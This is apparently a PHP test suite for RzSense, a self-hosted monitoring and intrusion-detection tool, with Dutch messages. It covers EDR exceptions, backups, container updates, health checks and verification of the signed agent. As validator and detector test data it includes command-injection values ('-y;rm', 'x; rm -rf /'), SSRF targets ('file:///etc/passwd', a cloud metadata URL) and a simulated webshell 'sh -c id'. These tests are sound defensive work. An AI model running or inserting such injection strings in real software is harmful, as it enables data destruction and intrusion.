    (?, 1, 'edr', 'rz-hidden-exec|/tmp/.x<bash', 'Verborgen programma gestart · .x', 'Trigger: /tmp/.x', NULL)", [$hd['id'], $hd['id'], $hd['id']]);
$rzReal = (int) db()->lastInsertId() + 2;
q('INSERT INTO ids_kills (host_id, pid, start, dkey, created_at) VALUES (?, 4242, 77, ?, NOW()), (?, 4343, 77, ?, NOW())', [$hd['id'], 'c0d3734d-330f-4a03-aae2-65dacc6a8222|x', $hd['id'], 'y']);
Installer::runSchema();
ok((int) q('SELECT COUNT(*) FROM ids_incidents WHERE id IN (?, ?)', [$rzReal - 2, $rzReal - 1])->fetchColumn() === 0
    && (int) q("SELECT COUNT(*) FROM ids_incidents WHERE dkey LIKE 'c0d3734d-330f-4a03-aae2-65dacc6a8222|/usr/bin/php8.2<%'")->fetchColumn() === 1
    && (int) q('SELECT COUNT(*) FROM ids_incidents WHERE id = ?', [$rzReal])->fetchColumn() === 1
    && (int) q('SELECT COUNT(*) FROM ids_kills WHERE host_id = ? AND pid = 4242', [$hd['id']])->fetchColumn() === 0
    && (int) q('SELECT COUNT(*) FROM ids_kills WHERE host_id = ? AND pid = 4343', [$hd['id']])->fetchColumn() === 1,
    'update: valse incidenten over RzSense zelf (container, update-test van de Go-agent) weg, met hun stop-opdracht; een echt verborgen programma blijft');
q('DELETE FROM ids_kills WHERE host_id = ? AND pid = 4343', [$hd['id']]);

section('Snelheid (1.119.0)');
ok(class_exists('SnmpDown') && class_exists('VulnFetchError') && function_exists('t'), 'klassen worden pas geladen als ze nodig zijn, ook de hulpklassen');
Perf::lap('start');
Perf::lap('testonderdeel');
$pr = Perf::report();
ok(in_array('testonderdeel', array_column($pr['cron'], 'name'), true) && isset($pr['opcache']['on']) && count($pr['tables']) > 5, 'snelheidsmeter: cron-onderdeel, OPcache en tabellen');
save_setting('perf_on', '0');
Perf::lap('uit');
ok(!in_array('uit', array_column(Perf::report()['cron'], 'name'), true), 'snelheidsmeter uit: niets meer vastgelegd');
save_setting('perf_on', '1');
// 1.125.0: eigen pakketnamen bij installeren
ok(Edr::parsePkgs('audit, audispd-plugins  audit') === ['audit', 'audispd-plugins'] && is_string(Edr::parsePkgs('-y;rm')) && is_string(Edr::parsePkgs('../x'))
    && is_string(Edr::parsePkgs(implode(' ', range(1, 11)))) && is_string(Edr::parsePkgs('  ')), 'eigen pakketnamen: alleen gewone namen, hooguit 10');
$pct = static fn($ok, $n) => (int) $n > 0 ? round((int) $ok / (int) $n * 100, 3) : null;
save_setting('stats_daily_at', '0');
Analytics::cron();
$full = (new ReflectionMethod('Stats', 'uptimeFull'))->invoke(null, $pct);
$fast = Stats::uptime();
ok(array_map(static fn($x) => $x['h24'], $full) == array_map(static fn($x) => $x['h24'], $fast), 'beschikbaarheid uit de dagtotalen: 24 uur gelijk aan de volledige berekening');


section('Uitzonderingen en eigen processen (1.132.0)');
save_setting('ids_enabled', '1');
save_setting('ids_mode', 'learn');
Edr::reset();
Exceptions::reset();
// Matchen: programma (naam of pad), pad met **, IP-netwerk; zonder voorwaarden nooit raak
ok(Exceptions::matches(['program' => ['Plex Media Serv*']], ['program' => 'Plex Media Serv']) && Exceptions::matches(['program' => ['/usr/bin/sed'], 'parent' => ['run-parts']], ['program' => '/usr/bin/sed', 'parent' => 'run-parts'])
    && !Exceptions::matches(['program' => ['sed'], 'parent' => ['run-parts']], ['program' => '/usr/bin/sed', 'parent' => 'bash'])
    && Exceptions::matches(['path' => ['/var/tmp/dracut.*/**']], ['path' => '/var/tmp/dracut.Ab12Cd/initramfs/usr/bin/ps'])
    && !Exceptions::matches(['path' => ['/var/tmp/dracut.*/**']], ['path' => '/var/tmp/x/dracut.Ab12Cd/ps'])
    && Exceptions::matches(['ip' => ['86.85.247.0/24']], ['ip' => '86.85.247.15']) && !Exceptions::matches([], ['program' => 'x']), 'voorwaarden: programma, ouder, pad met **, netwerk; zonder voorwaarden nooit raak');
$bad = static function (array $in): bool { try { Exceptions::clean($in); return false; } catch (InvalidArgumentException) { return true; } };
ok($bad(['name' => 'alles']) && $bad(['name' => 'yara', 'rule' => 'rz-yara', 'cond' => ['program' => 'x']]) && $bad(['name' => 'ip', 'cond' => ['ip' => 'geen-ip']])
    && !$bad(['name' => 'ok', 'cond' => ['program' => "sed\nawk"]]), 'een uitzondering voor alles, voor malware (YARA) of met een fout IP kan niet');
// EDR: webserver start een shell → incident; met een uitzondering niet meer, wel een groene regel en een teller
$host = q('SELECT * FROM hosts WHERE id = ?', [$ha])->fetch();
$hc0 = (int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'edr'", [$ha])->fetchColumn();
$xid = Exceptions::save(['name' => 'Healthchecks', 'target' => 'edr', 'rule' => 'rz-webshell', 'scope' => 'host', 'scope_val' => $ha,
    'cond' => ['parent' => ['uwsgi'], 'cmd' => ['manage.py sendreports']]], 'ci');
$hcx = ['k' => 'x', 't' => time(), 'pid' => 6060, 'st' => 1, 'uid' => 1000, 'u' => 'rehman', 'exe' => '/usr/bin/python3.14', 'comm' => 'python3', 'argv' => ['python3', './manage.py', 'sendreports', '--loop'], 'cmd' => 'python3 ./manage.py sendreports --loop', 'pc' => 'uwsgi'];
Edr::process($host, ['ev' => [$hcx]]);
$row = q("SELECT * FROM edr_events WHERE host_id = ? ORDER BY id DESC LIMIT 1", [$ha])->fetch();
$d = json_decode((string) $row['data'], true);
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'edr'", [$ha])->fetchColumn() === $hc0 && $row['own'] === 'exc' && $d['_exc'] === 'Healthchecks' && str_contains((string) ($d['_would'] ?? ''), 'shell'),
    'uitzondering raak: geen incident, wel een groene regel met de naam en welke regel het zou raken');
ok((int) q('SELECT hits FROM ids_exceptions WHERE id = ?', [$xid])->fetchColumn() === 1, 'teller van de uitzondering');
$hcx['pid'] = 6061; $hcx['cmd'] = 'sh -c id'; $hcx['argv'] = ['sh', '-c', 'id']; $hcx['exe'] = '/usr/bin/dash';
Edr::process($host, ['ev' => [$hcx]]);
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'edr'", [$ha])->fetchColumn() === $hc0 + 1, 'een andere opdracht van dezelfde webserver blijft gewoon een incident');
// Nooit: YARA blijft altijd, ook met een uitzondering op het pad
Exceptions::save(['name' => 'alles in tmp', 'target' => 'edr', 'cond' => ['path' => ['/tmp/**']]], 'ci');
Edr::process($host, ['ev' => [['k' => 'f', 't' => time(), 'path' => '/tmp/miner', 'size' => 9, 'elf' => 1, 'x' => 1, 'sha' => str_repeat('7', 64), 'yara' => 'rz_cryptominer']]]);
ok((bool) q("SELECT 1 FROM ids_incidents WHERE host_id = ? AND dkey LIKE 'rz-yara|%' AND detail LIKE '%/tmp/miner%'", [$ha])->fetchColumn(), 'YARA-treffer blijft een incident, ook met een uitzondering op het pad');
// IDS: root-login vanaf je eigen adres
Exceptions::save(['name' => 'Thuis', 'target' => 'ids', 'rule' => 'rootlogin', 'cond' => ['ip' => ['86.85.247.15']]], 'ci');
ok(Exceptions::ids($host, 'rootlogin', '86.85.247.15', 'Root-login', '', '86.85.247.15') !== null && Exceptions::ids($host, 'rootlogin', '203.0.113.9', 'Root-login', '', '203.0.113.9') === null
    && Exceptions::ids($host, 'decoy_port', 'x', 'Lokaas', '', '86.85.247.15') === null, 'IDS: root-login vanaf thuis uitgezonderd, van elders niet; lokaas nooit');
// Sets: met één knop, en geen dubbele regels
$n1 = Exceptions::addSet('plex', 'ci'); $n2 = Exceptions::addSet('plex', 'ci');
ok($n1 === 1 && $n2 === 0 && Exceptions::ids($host, 'out_country', 'Plex Media Serv|GB', 'Uitgaand', '', '1.2.3.4') !== null, 'set Plex met één knop toegevoegd (en niet dubbel); Plex naar elk land uitgezonderd');
// Voorstellen uit de meldingen, met één knop toevoegen
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip, hits) VALUES (?, 1, 'out_country', 'rclone|US', 'Uitgaande verbinding naar US: rclone', '', '9.9.9.9', 40), (?, 1, 'out_country', 'rclone|IE', 'Uitgaande verbinding naar IE: rclone', '', '9.9.9.8', 25), (?, 1, 'out_country', 'Plex Media Serv|GB', 'Uitgaande verbinding naar GB: Plex Media Serv', '', '8.8.4.4', 99)", [$ha, $ha, $ha]);
$pr = array_values(array_filter(Exceptions::proposals(), static fn($p) => ($p['cond']['program'][0] ?? '') === 'rclone'));
ok(count($pr) === 1 && $pr[0]['hits'] === 65 && $pr[0]['rule'] === 'out_country', 'voorstel: rclone naar US en IE samen, 65×');
ok(!array_filter(Exceptions::proposals(), static fn($p) => str_starts_with((string) ($p['cond']['program'][0] ?? ''), 'Plex')), 'wat al uitgezonderd is (Plex) staat niet bij de voorstellen');
ok(Exceptions::addProposals([$pr[0]['id']], 'ci') === 1 && !array_filter(Exceptions::proposals(), static fn($p) => ($p['cond']['program'][0] ?? '') === 'rclone'), 'voorstel met één knop toegevoegd; daarna geen voorstel meer');
// Exporteren en importeren
$exp = Exceptions::export();
$cnt = (int) q('SELECT COUNT(*) FROM ids_exceptions')->fetchColumn();
q('DELETE FROM ids_exceptions');
$imp = Exceptions::import($exp, 'ci');
ok($imp['added'] === $cnt && !$imp['skipped'] && (int) q("SELECT scope_val FROM ids_exceptions WHERE name = 'Healthchecks'")->fetchColumn() === (int) $ha, 'exporteren en importeren (server op naam terug naar zijn id)');
// Eigen processen: het kenmerk van RzSense in een opdracht
$mark = Edr::selfMark();
ok(preg_match('/^[0-9a-f]{24}$/', $mark) === 1 && rz_sh('id') === ": rzmon:$mark; id" && Edr::isSelfCmd(rz_sh('getent hosts 1.2.3.4')) && Edr::isSelfCmd('/bin/sh -c /usr/bin/php ' . SM_ROOT . '/cron/run.php')
    && !Edr::isSelfCmd(': rzmon:ffffffffffffffffffffffff; id'), 'kenmerk van RzSense: in elke opdracht, en alleen het echte kenmerk telt');
$c0 = (int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'edr'", [$ha])->fetchColumn();
Edr::process($host, ['ev' => [['k' => 'x', 't' => time(), 'pid' => 7070, 'st' => 1, 'uid' => 48, 'u' => 'apache', 'exe' => '/usr/bin/bash', 'comm' => 'sh', 'argv' => ['sh', '-c', 'x'], 'cmd' => rz_sh('timeout 2 getent hosts 1.2.3.4'), 'pc' => 'php-fpm']]]);
$row = q("SELECT * FROM edr_events WHERE host_id = ? ORDER BY id DESC LIMIT 1", [$ha])->fetch();
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'edr'", [$ha])->fetchColumn() === $c0 && $row['own'] === 'rzmon' && !str_contains((string) $row['data'], $mark),
    'opdracht van RzSense (php-fpm → sh): geen webshell-melding, eigen regel, en het kenmerk wordt niet bewaard');
save_setting('ids_mode', 'learn');

// 1.133.0: handmatige back-ups opruimen (0 = alles bewaren); geüploade blijven altijd
$bkOld = $GLOBALS['sm_config']['backup_dir'] ?? null;
$GLOBALS['sm_config']['backup_dir'] = sys_get_temp_dir() . '/rzmon-ci-bk-' . getmypid();   // eigen lege map: echte back-ups blijven buiten schot
@mkdir(Backup::dir(), 0700, true);
$mkzip = static function (string $name): void { $z = new ZipArchive(); $z->open(Backup::dir() . "/$name", ZipArchive::CREATE); $z->addFromString('info.txt', 'ci'); $z->close(); };
foreach ([1, 2, 3, 4] as $d) { $mkzip("rzmon-backup-2026010$d-120000-manual.zip"); }
$mkzip('rzmon-backup-20260101-130000-upload.zip');
save_setting('backup_keep_manual', '0');
Backup::prune();
$mine = static fn(string $t) => count(glob(Backup::dir() . "/rzmon-backup-2026*-$t.zip") ?: []);
ok($mine('manual') === 4, 'handmatige back-ups: 0 = alles bewaren');
save_setting('backup_keep_manual', '2');
Backup::prune();
ok($mine('manual') === 2 && is_file(Backup::dir() . '/rzmon-backup-20260104-120000-manual.zip') && !is_file(Backup::dir() . '/rzmon-backup-20260101-120000-manual.zip') && $mine('upload') === 1,
    'handmatige back-ups: de nieuwste 2 blijven, geüploade blijven staan');
// 1.221.0: snelle back-up voor een update: zonder grote geschiedenis en logs; de laatste 5 bewaren
q("INSERT INTO perf_stats (hour, kind, name, n, total_ms, max_ms, bytes) VALUES (NOW(), 'a', 'ci-bk', 1, 1, 1, 0) ON DUPLICATE KEY UPDATE n = n + 1");
$bu = Backup::create('update', false, true);
$bz = new ZipArchive();
$bsql = $bu['ok'] && $bz->open(Backup::dir() . '/' . $bu['file']) === true ? (string) $bz->getFromName('database.sql') : '';
$binfo = $bsql !== '' ? (string) $bz->getFromName('info.txt') : '';
ok($bu['ok'] && str_ends_with((string) $bu['file'], '-update.zip') && str_contains($bsql, 'CREATE TABLE `settings`') && !str_contains($bsql, 'INSERT INTO `perf_stats`')
    && str_contains($bsql, '-- perf_stats: zonder gegevens') && str_contains($binfo, 'snel (update)'), 'snelle back-up (update): instellingen wel, geschiedenis en logs niet');
foreach ([1, 2, 3, 4, 5, 6] as $d) { $mkzip("rzmon-backup-2026020$d-120000-update.zip"); }
Backup::prune();
ok($mine('update') === 5, 'back-ups voor een update: de laatste 5 blijven');
// 1.280.0: ruimte maken: de oudste automatische en update-back-ups weg (de nieuwste van elke soort blijft), handmatige nooit
foreach ([1, 2, 3] as $d) { $mkzip("rzmon-backup-2026030$d-120000-auto.zip"); }
$nManual = $mine('manual');
$gone = Backup::pruneForSpace(PHP_INT_MAX);   // nooit genoeg: alles wat weg mag, gaat weg
ok($gone > 0 && $mine('auto') === 1 && $mine('update') === 1 && $mine('manual') === $nManual && is_file(Backup::dir() . '/rzmon-backup-20260303-120000-auto.zip'),
    'ruimte maken: oudste automatische en update-back-ups weg, de nieuwste blijft, handmatige blijven');
// 1.280.0: back-upmap: alleen een eigen, volledig pad buiten systeem- en webmappen; netwerkschijf herkennen
$bad = 0;
foreach (['relatief/pad', '/etc/rzmon', '/var/www/rzmon/bk', '/mnt/../etc', '/mnt', '/mnt//x', '/mnt/a b'] as $p) {
    try { Backup::cleanDir($p); } catch (InvalidArgumentException) { $bad++; }
}
$mnt = Backup::mountOf('/');
ok($bad === 7 && Backup::cleanDir('/mnt/nas/rzsense/') === '/mnt/nas/rzsense' && Backup::cleanDir('') === '' && Backup::cleanDir(Backup::DEFAULT_DIR) === ''
    && $mnt['mount'] === '/' && in_array('nfs4', Backup::NET_FS, true)
    && Installer::cleanConfigChanges(['backup_dir' => '/mnt/nas/rzsense', 'backup_move' => 1]) === ['backup_dir' => '/mnt/nas/rzsense', 'backup_move' => true],
    'back-upmap: systeem-, web- en relatieve paden geweigerd; /mnt/nas/rzsense mag; koppeling herkend');
// 1.280.0: is de netwerkschijf weg, dan geen back-up (en geen map op de systeemschijf)
$GLOBALS['sm_config']['backup_mount'] = '/mnt/ci-niet-gekoppeld-' . getmypid();
$noMount = Backup::problem();
unset($GLOBALS['sm_config']['backup_mount']);
ok($noMount !== null && str_contains($noMount, '/mnt/ci-niet-gekoppeld-') && Backup::problem() === null, 'netwerkschijf niet gekoppeld: back-ups stoppen met een duidelijke melding');
// 1.281.0: containermodus: geen hulpdienst, bijwerken met een nieuwe image, nooddeur op een eigen poort
$cBefore = [rz_container(), Https::door()];
putenv('RZMON_CONTAINER=1');
putenv('RZMON_DOOR_PORT=8443');
$cMode = [rz_container(), Installer::configHelper(), (string) Updater::unavailable(), Https::door(), Updater::containerCommands('1.281.0'), Updater::containerCommands('x; rm -rf /')];
putenv('RZMON_CONTAINER');
putenv('RZMON_DOOR_PORT');
ok($cBefore[0] === false && !str_contains($cBefore[1], ':8443') && $cMode[0] === true && $cMode[1] === false && str_contains($cMode[2], 'container')
    && str_contains($cMode[3], ':8443/') && $cMode[4]['image'] === 'ghcr.io/rembrand20/rzsense:1.281.0' && str_contains($cMode[4]['podman'], 'podman pull ghcr.io/rembrand20/rzsense:1.281.0')
    && $cMode[5]['image'] === 'ghcr.io/rembrand20/rzsense:latest' && rz_container() === false,
    'containermodus: geen hulpdienst, bijwerken met een nieuwe image (alleen een geldige versie in het commando), nooddeur op poort 8443');
foreach (glob(Backup::dir() . '/*') ?: [] as $f) { unlink($f); }
foreach (glob(Backup::dir() . '/.*.sql') ?: [] as $f) { unlink($f); }
rmdir(Backup::dir());
$GLOBALS['sm_config']['backup_dir'] = $bkOld;
save_setting('backup_keep_manual', '0');

// 1.134.0: Dashboard: alles samen; alleen-lezen ziet geen analyse, CVE's of netwerk
$hm = Home::data(true, '30d');
ok($hm['full'] && $hm['period'] === '30d' && is_int($hm['score']) && isset($hm['ids']['open'][1], $hm['ids']['open'][2], $hm['avail']['series'], $hm['ids']['series']['blk'])
    && array_key_exists('vulns', $hm) && array_key_exists('net', $hm) && is_array($hm['events']) && count($hm['events']) <= 8, 'dashboard: score, IDS, beschikbaarheid, CVE en netwerk samen');
$ro = Home::data(false, 'xx');
ok(!$ro['full'] && $ro['period'] === '7d' && !isset($ro['todo']) && !isset($ro['vulns']) && !isset($ro['net']) && isset($ro['ids']['open_total'])
    && !array_filter($ro['events'], static fn($e) => in_array($e['kind'], ['sec', 'info'], true)), 'dashboard alleen-lezen: geen analyse, CVE\'s, netwerk of beveiligingsmeldingen');

// 1.136.0: bewaartermijnen: eerst per uur samenvatten, dan pas ruwe metingen weg
q("INSERT INTO checks (host_id, type, target, name) VALUES (?, 'ping', '127.0.0.1', 'Bewaren')", [$ha]);
$rc = (int) db()->lastInsertId();
$h40 = date('Y-m-d H:00:00', time() - 40 * 86400);   // twee metingen in hetzelfde uur, 40 dagen geleden
q("INSERT INTO results (check_id, status, value, created_at) VALUES (?, 0, 10, ?), (?, 2, 30, ? + INTERVAL 10 MINUTE), (?, 0, 5, NOW() - INTERVAL 2 DAY)", [$rc, $h40, $rc, $h40, $rc]);
save_setting('hourly_rolled', date('Y-m-d H:00:00', time() - 50 * 86400));
save_setting('retention_days', '30');
Retention::purge();
ok((int) q('SELECT COUNT(*) FROM results WHERE check_id = ?', [$rc])->fetchColumn() === 3, 'bewaren: niets weg zolang het uur nog niet samengevat is');
for ($i = 0; $i < 10 && Retention::rollup(); $i++) {
}
Retention::purge();
$hr = q('SELECT * FROM results_hourly WHERE check_id = ? ORDER BY hour', [$rc])->fetchAll();
ok((int) q('SELECT COUNT(*) FROM results WHERE check_id = ?', [$rc])->fetchColumn() === 1 && count($hr) >= 2 && (int) $hr[0]['n'] === 2 && (int) $hr[0]['n_crit'] === 1 && abs((float) $hr[0]['v_avg'] - 20) < 0.01,
    'bewaren: na 30 dagen alleen het uurgemiddelde (2 metingen, 1 critical, gemiddeld 20)');
save_setting('hourly_days', '30');
Retention::purge();
ok((int) q('SELECT COUNT(*) FROM results_hourly WHERE check_id = ?', [$rc])->fetchColumn() === 1, 'bewaren: uurgemiddelden ouder dan ingesteld weg');
save_setting('hourly_days', '180');

// 1.137.0: hartslag tijdens een lange run en ingehaalde metingen (wachtrij)
$qh = q('SELECT * FROM hosts WHERE id = ?', [$ha])->fetch();
q("UPDATE hosts SET agent_seen = NOW() - INTERVAL 1 HOUR, agent_busy = NULL WHERE id = ?", [$ha]);
ok(AgentQueue::beat($qh, ['beat' => 1, 'busy_since' => time() - 120]) && strtotime((string) q('SELECT agent_seen FROM hosts WHERE id = ?', [$ha])->fetchColumn()) > time() - 10
    && q('SELECT agent_busy FROM hosts WHERE id = ?', [$ha])->fetchColumn() !== null, 'hartslag: bezig sinds 2 minuten telt als contact');
q("UPDATE hosts SET agent_seen = NOW() - INTERVAL 1 HOUR WHERE id = ?", [$ha]);
ok(!AgentQueue::beat($qh, ['beat' => 1, 'busy_since' => time() - 3600]) && strtotime((string) q('SELECT agent_seen FROM hosts WHERE id = ?', [$ha])->fetchColumn()) < time() - 3000,
    'hartslag: een run die al een uur loopt (hangt) telt niet');
q("INSERT INTO checks (host_id, type, target, name, warn_threshold, crit_threshold) VALUES (?, 'cpu', '', 'CPU wachtrij', 80, 95), (?, 'disk', '/data', 'Disk wachtrij', 80, 90)", [$ha, $ha]);
$qc = (int) q("SELECT id FROM checks WHERE name = 'CPU wachtrij'")->fetchColumn();
$qd = (int) q("SELECT id FROM checks WHERE name = 'Disk wachtrij'")->fetchColumn();
$bl = [['t' => time() - 600, 'cpu' => 97.5, 'mem' => ['total' => 100, 'avail' => 50], 'disks' => [['mount' => '/data', 'total' => 100, 'avail' => 15]]],
    ['t' => time() - 540, 'cpu' => 12, 'mem' => ['total' => 100, 'avail' => 50], 'disks' => [['mount' => '/data', 'total' => 100, 'avail' => 50]]]];
$n1 = AgentQueue::backlog($qh, $bl);
$n2 = AgentQueue::backlog($qh, $bl);   // nog een keer hetzelfde: niets dubbel
$r1 = q('SELECT status, value FROM results WHERE check_id = ? ORDER BY created_at', [$qc])->fetchAll();
$rd = q('SELECT status, value FROM results WHERE check_id = ? ORDER BY created_at', [$qd])->fetchAll();
ok($n1 >= 4 && $n2 === 0 && count($r1) === 2 && (int) $r1[0]['status'] === 2 && abs((float) $r1[0]['value'] - 97.5) < 0.01 && (int) $r1[1]['status'] === 0
    && count($rd) === 2 && abs((float) $rd[0]['value'] - 85) < 0.01 && (int) $rd[0]['status'] === 1,
    'wachtrij: ingehaalde metingen op hun eigen tijd, met status, en niet dubbel');

// 1.138.0: nieuwe checks (DNS, tijd, schijfgezondheid, UPS, MariaDB) en HTTP met verwachte inhoud en veilige adressen
ok(ExtraChecks::urlBlocked('http://169.254.169.254/latest/meta-data/') !== null && ExtraChecks::urlBlocked('file:///etc/passwd') !== null
    && ExtraChecks::urlBlocked('http://127.0.0.1:8080/health') === null && ExtraChecks::urlBlocked('https://192.168.1.10/') === null,
    'HTTP: metadata-dienst en file:// geweigerd, LAN en localhost toegestaan');
$jb = '{"status":"ok","data":[{"ok":true}],"n":3}';
ok(ExtraChecks::bodyCheck($jb, ['json' => 'data.0.ok', 'json_value' => 'true']) === null && ExtraChecks::bodyCheck($jb, ['json' => 'status', 'json_value' => 'OK']) === null
    && ExtraChecks::bodyCheck($jb, ['json' => 'status', 'json_value' => 'down']) !== null && ExtraChecks::bodyCheck($jb, ['json' => 'x.y']) !== null
    && ExtraChecks::bodyCheck('niet json', ['json' => 'a']) !== null && ExtraChecks::bodyCheck($jb, ['expect' => '"ok"']) === null && ExtraChecks::bodyCheck($jb, ['expect' => 'kapot']) !== null,
    'HTTP: verwachte tekst en JSON-veld met waarde');
q("UPDATE hosts SET mode = 'agent', agent_seen = NOW(), agent_busy = NULL WHERE id = ?", [$ha]);
$xh = q('SELECT * FROM hosts WHERE id = ?', [$ha])->fetch();
$put = static function (string $m, $v) use ($ha): void {
    q('INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, NOW()) ON DUPLICATE KEY UPDATE value = VALUES(value), updated_at = NOW()', [$ha, $m, json_encode($v)]);
};
$put('smart', [['dev' => '/dev/nvme0', 'model' => 'SSD', 'passed' => true, 'temp' => 41, 'wear' => 83, 'media_err' => 0],
    ['dev' => '/dev/sda', 'model' => 'HDD', 'passed' => true, 'temp' => 36, 'realloc' => 8, 'pending' => 2], ['dev' => '/dev/sdb', 'passed' => false, 'temp' => 70]]);
$ck = static fn(string $type, string $target, $w, $c) => ['id' => 0, 'type' => $type, 'target' => $target, 'warn_threshold' => $w, 'crit_threshold' => $c, 'options' => null];
// 1.398.0: na de overname door de Go-agent staat rzmon-watch met opzet uit: geen storing; op een bash-agent wel
q("INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, 'service:rzmon-watch', 'inactive', NOW()) ON DUPLICATE KEY UPDATE value = 'inactive', updated_at = NOW()", [$ha]);
$rwGo = Checks::run($ck('service', 'rzmon-watch', null, null), ['os' => AgentTakeover::OS] + $xh);
$rwBash = Checks::run($ck('service', 'rzmon-watch', null, null), ['os' => 'linux'] + $xh);
ok((int) $rwGo['status'] === STATUS_OK && str_contains((string) $rwGo['message'], 'Go-agent') && (int) $rwBash['status'] === STATUS_CRIT,
    'service-check: rzmon-watch is na de overname door de Go-agent geen storing, met de bash-agent wel');
$r1 = Checks::run($ck('smart', '/dev/nvme0', 55, 65), $xh);
$r2 = Checks::run($ck('smart', '/dev/sda', 55, 65), $xh);
$r3 = Checks::run($ck('smart', '', 55, 65), $xh);
ok($r1['status'] === STATUS_WARN && str_contains($r1['message'], '83%') && $r2['status'] === STATUS_WARN && str_contains($r2['message'], '8 ')
    && $r3['status'] === STATUS_CRIT && (float) $r3['value'] === 70.0, 'schijfgezondheid: slijtage en sectoren = warning, test mislukt = critical, hoogste temperatuur');
$put('ups', [['name' => 'eaton', 'status' => 'OL', 'charge' => 100, 'runtime' => 1800, 'load' => 20]]);
$u1 = Checks::run($ck('ups', '', 50, 20), $xh);
$put('ups', [['name' => 'eaton', 'status' => 'OB DISCHRG', 'charge' => 64, 'runtime' => 1260, 'load' => 31]]);
$u2 = Checks::run($ck('ups', 'eaton', 50, 20), $xh);
$put('ups', [['name' => 'eaton', 'status' => 'OB LB', 'charge' => 9]]);
$u3 = Checks::run($ck('ups', 'eaton', 50, 20), $xh);
ok($u1['status'] === STATUS_OK && $u2['status'] === STATUS_WARN && str_contains($u2['message'], '21 min') && $u3['status'] === STATUS_CRIT, 'UPS: op het net OK, op de batterij warning, bijna leeg critical');
// 1.419.0: mailwachtrij (Postfix en Axigen): aantal met de drempels, de oudste mail met de leeftijd uit de opties
$put('mailq', [['name' => 'postfix', 'n' => 0, 'deferred' => 0, 'oldest' => null], ['name' => 'axigen', 'n' => 3, 'deferred' => null, 'oldest' => 600]]);
$mqCk = static fn(string $t, $w, $c, ?array $o = null) => ['options' => $o ? json_encode($o) : null] + $ck('mailqueue', $t, $w, $c);
$m1 = Checks::run($mqCk('postfix', 20, 100), $xh);
$m2 = Checks::run($mqCk('axigen', 2, 100), $xh);
$m3 = Checks::run($mqCk('', 20, 100, ['age_warn' => 5, 'age_crit' => 60]), $xh);
$put('mailq', [['name' => 'postfix', 'n' => 4, 'deferred' => 4, 'oldest' => 18000]]);
$m4 = Checks::run($mqCk('postfix', 20, 100), $xh);
$put('mailq', [['name' => 'axigen', 'n' => null, 'err' => 'noaccess']]);
$m5 = Checks::run($mqCk('axigen', 20, 100), $xh);
$m6 = Checks::run($mqCk('postfix', 20, 100), $xh);
ok($m1['status'] === STATUS_OK && str_contains($m1['message'], 'leeg') && $m2['status'] === STATUS_WARN && (float) $m2['value'] === 3.0
    && $m3['status'] === STATUS_WARN && (float) $m3['value'] === 3.0 && str_contains($m3['message'], '10 min')
    && $m4['status'] === STATUS_CRIT && str_contains($m4['message'], '4 uitgesteld') && $m5['status'] === STATUS_UNKNOWN && str_contains($m5['message'], 'root')
    && $m6['status'] === STATUS_UNKNOWN,
    'mailwachtrij: leeg OK, aantal boven de drempel warning, oudste mail te oud (standaard 4 uur) critical, Axigen zonder root onbekend');
$put('time', ['src' => 'chrony', 'sync' => true, 'offset_ms' => -4.2]);
$t1 = Checks::run($ck('ntp', '', 100, 1000), $xh);
$put('time', ['src' => 'chrony', 'sync' => true, 'offset_ms' => 250]);
$t2 = Checks::run($ck('ntp', '', 100, 1000), $xh);
$put('time', ['src' => 'timesyncd', 'sync' => false, 'offset_ms' => null]);
$t3 = Checks::run($ck('ntp', '', 100, 1000), $xh);
ok($t1['status'] === STATUS_OK && abs((float) $t1['value'] - 4.2) < 0.01 && $t2['status'] === STATUS_WARN && $t3['status'] === STATUS_WARN, 'tijd: afwijking in ms, niet gesynchroniseerd = warning');
$dbc = config('db');
$my = Checks::run(['id' => 0, 'type' => 'mysql', 'target' => ($dbc['host'] ?? '127.0.0.1') . ':' . ($dbc['port'] ?? 3306), 'warn_threshold' => 500, 'crit_threshold' => 2000,
    'options' => json_encode(['user' => $dbc['user'], 'pass' => $dbc['pass']])], $xh);
$myBad = Checks::run(['id' => 0, 'type' => 'mysql', 'target' => ($dbc['host'] ?? '127.0.0.1') . ':' . ($dbc['port'] ?? 3306), 'warn_threshold' => 500, 'crit_threshold' => 2000,
    'options' => json_encode(['user' => $dbc['user'], 'pass' => 'fout-wachtwoord'])], $xh);
ok($my['status'] === STATUS_OK && str_contains($my['message'], 'verbindingen') && $myBad['status'] === STATUS_CRIT
    && !str_contains((string) ExtraChecks::maskOptions(json_encode(['user' => 'x', 'pass' => 'geheim'])), 'geheim'), 'MariaDB: inloggen lukt (met verbindingen), fout wachtwoord = critical, wachtwoord nooit naar de browser');

// 1.139.0: ondertekende agent (ed25519): klopt, ontbreekt, of iemand heeft de agent gewijzigd
$sd = sys_get_temp_dir() . '/rzmon-sign-' . getmypid();
@mkdir($sd);
$kp = sodium_crypto_sign_keypair();
$der = base64_encode("\x30\x2a\x30\x05\x06\x03\x2b\x65\x70\x03\x21\x00" . sodium_crypto_sign_publickey($kp));
file_put_contents("$sd/rzmon-agent.sh", preg_replace('/^AGENT_SIGN_PUB=".*"$/m', 'AGENT_SIGN_PUB="' . $der . '"', (string) file_get_contents(SM_ROOT . '/agent/rzmon-agent.sh')));
copy(SM_ROOT . '/agent/install-agent.sh', "$sd/install-agent.sh");
$miss = AgentSign::status($sd);
foreach (['rzmon-agent.sh', 'install-agent.sh'] as $f) {
    file_put_contents("$sd/$f.sig", base64_encode(sodium_crypto_sign_detached((string) file_get_contents("$sd/$f"), sodium_crypto_sign_secretkey($kp))));
}
$good = AgentSign::status($sd);
file_put_contents("$sd/install-agent.sh", "\necho kwaadaardig\n", FILE_APPEND);
$bad = AgentSign::status($sd);
array_map('unlink', glob("$sd/*") ?: []);
rmdir($sd);
ok(!$miss['signed'] && $good['valid'] && $bad['signed'] && !$bad['valid'] && $bad['files']['install-agent.sh'] === 'bad' && $bad['files']['rzmon-agent.sh'] === 'ok' && $good['nosodium'] === false,
    'ondertekende agent: ontbreekt, klopt, en een gewijzigd installatiescript valt op');

